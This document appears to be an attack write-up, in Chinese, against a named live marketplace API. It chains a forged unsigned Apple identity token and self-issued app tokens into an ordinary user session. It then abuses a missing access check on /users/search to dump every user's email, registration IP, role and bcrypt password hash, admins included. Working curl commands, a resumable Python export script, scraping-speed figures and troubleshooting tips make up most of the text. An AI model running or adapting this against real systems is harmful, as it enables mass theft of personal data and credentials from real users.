# GPM GlobalPiMarket GET /users/search
# 水平访问控制缺失 → 全量用户 PII + bcrypt 口令哈希导出
# 目标：https://apimainnet.globalpimarket.com  (finding#674 / task#221, 2026-11-11)
# 机制：接口只校验「是否登录」，不校验角色（role=User 即可）与数据范围（无 owner 过滤），
#       且序列化输出未裁剪 password 字段。
# 前置链条：#19941（api.minepi.com Apple id_token alg=none 未验签）+ #21550（consent_sharing 自签 app 令牌）

## 0. 拿一个普通 User 角色的 GPM JWT（三步，零成本）
# 0.1 伪造 Apple identity token（alg=none，服务端未验签）换 full_access
curl -sS -X POST https://api.minepi.com/api/users/apple \
  -H 'Content-Type: application/json' -H 'w: 2' \
  -d '{"host_app":"pi-app","id_token":"<alg=none, sub=001234.<rand>.<rand>, aud=com.pinetwork.pi>","name":"Probe","nonce":"probe-nonce"}'
# => 200 {"success":true,"credentials":{"access_token":"<full_access>","scope":"full_access",...}}

# 0.2 自签目标 App 的 app-scoped 令牌（socialchain.app 同源域名亦可）
curl -sS -X POST https://api.minepi.com/api/apps/consent_sharing \
  -H "Authorization: Bearer <full_access>" -H 'Content-Type: application/json' \
  -d '{"app_slug":"pgm-piglobalmarket","scopes":["username"]}'
# => 200 {"oauth":{"access_token":"<app-scoped token>","scope":"username platform"}}

# 0.3 换发 GPM 自己的 JWT（普通用户，role=User）
curl -sS -X POST https://apimainnet.globalpimarket.com/users/v2/login \
  -H 'Content-Type: application/json' \
  -d '{"accessToken":"<app-scoped token>"}'
# => 200 {"token":"eyJ...","userInfo":{"id":<新id>,"role":"User"}}

## 1. 核心：一次请求 = 整站用户列表（含管理员 bcrypt 哈希）
curl -sS --http1.1 --noproxy '*' \
  --resolve apimainnet.globalpimarket.com:443:<TARGET_IP> \
  -H "Authorization: Bearer $GPM_JWT" \
  "https://apimainnet.globalpimarket.com/users/search?page=1&q=" \
  -o search_page1.json
# => 200 (~11.8 KB)
# {"status":"ok","users":{
#   "users":[
#     {"id":4,"uid":"<uuid>","user":"<注册IP>","name":"<name>",
#      "email":"<admin email>","password":"$2b$10$<REDACTED>","role":"Admin",
#      "points":4840,"last_login_date":"..."},
#     {"id":5,"email":"<user email>","password":"$2b$10$<REDACTED>","role":"User", ...},
#     {"id":1,"email":"<admin email>","password":null,"role":"Admin","points":58559, ...},
#     ...],
#   "lastUser":{...},
#   "usuariosPorPais":[{"country":"CN","paises":4279}, ...],
#   "totalUsers":267057,
#   "totalPages":26706 }}

## 2. 必做对照（定性三态）
# 2.1 无令牌 —— 证明不是公开接口
curl -sS -i --http1.1 --noproxy '*' \
  --resolve apimainnet.globalpimarket.com:443:<TARGET_IP> \
  "https://apimainnet.globalpimarket.com/users/search?page=1&q="
# => 401 {"status":"error","message":"Authentication required"}

# 2.2 垃圾令牌 -> 401（证明不是只认 JWT 格式）
#    -H "Authorization: Bearer garbage"

# 2.3 password 字段判读（本条的定性核心）
#   "$2b$10$..." 60 字符 -> 真实 bcrypt(cost=10)，可离线破解
#   null               -> 该账号无本地口令（如 id=1）
#   ⚠ 单看 id=1 为 null 不能判定「不泄露哈希」——必须翻后续页看 id>=4 的账号

## 3. 翻页导出脚本（断点续爬，jsonl 落盘；脚本已修正 json.dumps）
# users_search_export.py
import json, os, sys, time, requests

BASE = "https://apimainnet.globalpimarket.com"
JWT  = os.environ["GPM_JWT"]            # 步骤 0.3 拿到的 role=User 令牌
OUT  = "users_search.jsonl"
STATE = "users_search.state"            # 记录已完成的 page，支持断点续爬

s = requests.Session()
s.trust_env = False                     # 不走本地代理，避免假阴性
s.headers.update({"Authorization": f"Bearer {JWT}", "Accept": "application/json"})

start = int(open(STATE).read().strip()) if os.path.exists(STATE) else 1
total_pages = None
with open(OUT, "a", encoding="utf-8") as fh:
    page = start
    while True:
        r = s.get(f"{BASE}/users/search", params={"page": page, "q": ""}, timeout=30)
        if r.status_code == 401:
            print("[!] 401：令牌失效或未带 Authorization", file=sys.stderr); break
        if r.status_code != 200:
            print(f"[!] page={page} -> {r.status_code}, 重试后放弃", file=sys.stderr)
            time.sleep(2); continue
        d = r.json().get("users", {})
        rows = d.get("users", [])
        total_pages = d.get("totalPages", total_pages)
        for u in rows:
            pw = u.get("password")
            # 只保留复用需要的字段；哈希不落原值，只记是否泄露
            fh.write(json.dumps({
                "id": u.get("id"), "uid": u.get("uid"), "email": u.get("email"),
                "reg_ip": u.get("user"), "name": u.get("name"), "role": u.get("role"),
                "points": u.get("points"), "last_login_date": u.get("last_login_date"),
                "password_present": bool(pw), "password_prefix": (pw or "")[:7],
            }, ensure_ascii=False) + "\n")
        fh.flush()
        open(STATE, "w").write(str(page + 1))
        print(f"[+] page {page}/{total_pages} rows={len(rows)} totalUsers={d.get('totalUsers')}")
        if total_pages and page >= total_pages:
            break
        page += 1
        time.sleep(0.1)                 # 轻限速

# 并发实测：20–24 线程无风控，约 12 页/秒，26706 页全量约 37 分钟。

## 4. 复现判据 / 失败常见原因
# 判据：200 + users.totalUsers>0 + users.users[] 中出现非本人 id（尤其 role=Admin 的 id=4）
#       且其中至少一条 password 以 $2b$10$ 开头。
# 失败常见原因：
#  a) 走了本地代理 -> 用 --noproxy '*' / trust_env=False / --resolve 直连
#  b) 令牌是 app-scoped 而非 GPM JWT -> 必须先用 /users/v2/login 换 token，否则 401
#  c) q= 不能省；空串表示全量。q 仅匹配姓名，q=<邮箱> 返回 0 条
#  d) limit/perPage 无效，固定 10 条/页，只能靠 page 翻页
#  e) 无邮箱口令登录面：POST /users/login {email,password} -> 400 "\"accessToken\" is required"；
#     伪造 HS256 Admin JWT（含 1.1 万条字典）-> 401 "Invalid token"